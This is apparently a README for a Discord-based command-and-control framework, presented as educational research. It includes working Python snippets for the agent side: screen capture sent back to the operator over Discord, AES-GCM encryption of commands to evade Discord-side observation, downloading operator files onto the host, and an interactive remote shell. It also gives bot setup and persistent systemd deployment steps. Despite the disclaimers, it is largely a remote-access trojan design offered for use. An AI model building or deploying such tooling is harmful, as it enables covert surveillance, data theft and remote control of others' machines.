# Discord C2 Architecture Research

**Disclaimer: This is for education purposes only.** This project investigates Discord API communication patterns, asynchronous task management, session identification, and security implications of command-and-control architectures.

## Overview

This experimental Python project implements a Discord-based C2 (Command & Control) framework with modular handling for various communication patterns. It demonstrates:

- Asynchronous message handling via discord.py
- Session identification using Discord thread IDs
- Optional encryption layer (AES-GCM)
- Multi-modal interactions: screenshots, audio, interactive shells, file transfers

## Architecture

```
Operator (Discord User)          Agent (Python Process)
┌─────────────────────────┐      ┌─────────────────────────┐
│ Control Channel         │◄────►│ Handle Discord Events   │
│  - type: "shell_open"   │      │ - message_create()      │
│  - type: "screenshot"   │      │ - interaction_create()  │
│  - type: "audio"        │      │                         │
│  - file attachments     │      │ handle() dispatcher     │
└─────────────────────────┘      └─────────────────────────┘
                                                  │
                                                  ▼
                                          ┌─────────────────┐
                                          │ Feature Modules   │
                                          │ - Shell (PTY)     │
                                          │ - Screenshot      │
                                          │ - Audio Capture   │
                                          │ - File Transfer   │
                                          └─────────────────┘
```

## Optional Upgrades

### 5.1 Encryption Layer

AES-GCM encryption for message payloads using pre-shared key. Prevents Discord-side observers from reading commands.

```python
# .env
ENCRYPTION_KEY="hex-encoded-32-byte-key"
```

Usage:

```python
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
import os, json

def encrypt_payload(data: dict, key: bytes) -> str:
    aesgcm = AESGCM(key)
    nonce = os.urandom(12)
    ct = aesgcm.encrypt(nonce, json.dumps(data).encode(), None)
    return (nonce + ct).hex()

def decrypt_payload(enc_hex: str, key: bytes) -> dict:
    raw = bytes.fromhex(enc_hex)
    nonce, ct = raw[:12], raw[12:]
    aesgcm = AESGCM(key)
    return json.loads(aesgcm.decrypt(nonce, ct, None).decode())
```

### 5.2 Screenshot Module

Extend `handle()` with `type: "screenshot"` → PIL.ImageGrab, post as attachment.

```python
elif payload.get("type") == "screenshot":
    from PIL import ImageGrab
    img = ImageGrab.grab()
    img.save("/tmp/screenshot.png")
    await interaction.response.send_message("Screenshot:", file=discord.File("/tmp/screenshot.png"))
```

### 5.3 Interactive Shell Module

Operator sends `type: "shell_open"`, agent spawns interactive PTY loop, streams output as separate messages tagged by stream ID.

Features:

- PTY session spawning
- Non-blocking output streaming
- Stream ID tagging for multiple concurrent shells
- Automatic session cleanup

See `client.py` for `ShellModule` implementation.

### 5.4 File Upload (Operator → Agent)

Operator posts file to control channel as attachment; agent downloads via:

```python
url = message.attachments[0].url
async with aiohttp.ClientSession() as session:
    async with session.get(url) as resp:
        data = await resp.read()
        with open(f"/downloads/{filename}", "wb") as f:
            f.write(data)
```

## Setup

Use this project only in a private Discord server and an isolated, authorized test environment.

### 1. Create the Discord application

1. Open the [Discord Developer Portal](https://discord.com/developers/applications).
2. Select **New Application**, enter a name, and open **Bot** in the left sidebar.
3. Select **Reset Token** or **View Token** and copy the bot token.
4. Keep this token secret. Do not paste it into source code or commit it to Git.
5. Under **Privileged Gateway Intents**, enable **Message Content Intent**.

### 2. Invite the bot to a private server

1. Open **OAuth2 > URL Generator**.
2. Select the `bot` scope.
3. Grant only the permissions needed for testing, including:
   - Read Messages/View Channels
   - Send Messages
   - Attach Files
   - Read Message History
4. Open the generated URL and invite the bot to a server you control.

### 3. Collect the required IDs

1. In Discord, open **User Settings > Advanced**.
2. Enable **Developer Mode**.
3. Right-click your server name and choose **Copy Server ID**.
4. Right-click the private control channel and choose **Copy Channel ID**.

### 4. Create the environment file

On Linux or macOS:

```bash
cp .env.example .env
```

On Windows PowerShell:

```powershell
Copy-Item .env.example .env
```

Open `.env` and replace the example values:

```env
BOT_TOKEN=your-real-bot-token
WEBHOOK_URL=https://discord.com/api/webhooks/your-webhook-id/your-webhook-token
GUILD_ID=your-server-id
CHANNEL_ID=your-control-channel-id
```

Do not include quotation marks unless the value itself requires them.

### 5. Protect secrets

Create or update `.gitignore`:

```gitignore
.env
.venv/
__pycache__/
*.pyc
```

Verify that Git is not tracking `.env`:

```bash
git status --ignored
git check-ignore -v .env
```

If `.env` is already tracked, stop tracking it without deleting the local copy:

```bash
git rm --cached .env
```

### 6. Install Python dependencies

Create and activate a virtual environment.

Linux or macOS:

```bash
python3 -m venv .venv
source .venv/bin/activate
python -m pip install --upgrade pip
python -m pip install -r requirements.txt
```

Windows PowerShell:

```powershell
py -m venv .venv
.\.venv\Scripts\Activate.ps1
python -m pip install --upgrade pip
python -m pip install -r requirements.txt
```

### 7. Run and verify locally

Start the bot:

```bash
python server.py
```

You should see a Discord login message followed by a readiness message in the private control channel. Stop the process with `Ctrl+C`.

Before running [client.py](/home/grvns/Documents/Github Repo/Discord Bot/client.py), review every line and run it only on a system you own or are explicitly authorized to test. It contains remote-control and monitoring capabilities and can be invasive.

### 8. Deploy with a process manager

For a temporary controlled lab deployment, keep the virtual environment active and run:

```bash
python server.py
```

For a long-running Linux deployment, create a systemd service only on an authorized server:

1. Replace the placeholder paths and service account in this unit:

```ini
[Unit]
Description=Authorized Discord research bot
After=network.target

[Service]
Type=simple
WorkingDirectory=/absolute/path/to/Discord Bot
EnvironmentFile=/absolute/path/to/Discord Bot/.env
ExecStart=/absolute/path/to/Discord Bot/.venv/bin/python /absolute/path/to/Discord Bot/server.py
Restart=on-failure
User=your-limited-service-user

[Install]
WantedBy=multi-user.target
```

2. Save the unit as `/etc/systemd/system/discord-research-bot.service`.
3. Reload systemd, enable the service, and verify it:

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now discord-research-bot.service
sudo systemctl status discord-research-bot.service
sudo journalctl -u discord-research-bot.service -f
```

Use a dedicated non-privileged account and never run the bot as root or an administrator.

## Message Protocol

All messages are JSON dictionaries:

```json
{
  "type": "shell_open|screenshot|audio",
  "command": "ls -la",
  "stream_id": "optional-session-id"
}
```

## Security Considerations

- Bot token must be kept secret
- Encryption key should be 32 random bytes
- File downloads are restricted to predefined paths
- Shell sessions have timeout-based cleanup
- Rate limiting prevents abuse

## Project Structure

```
├── client.py      # Core bot logic, event handlers, handle() dispatcher
├── server.py      # Entry point, module initialization
├── requirements.txt
└── README.md
```

## Ethical Notice

This project is for educational research only. Understanding C2 architectures helps:

- Develop better defensive security measures
- Analyze malware communication patterns
- Improve incident response techniques

PS: Misuse of this code for unauthorized access is illegal and unethical.

## License

**License:** [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0/) Educational Use Only!
# Discord-C2-Architecture-Research
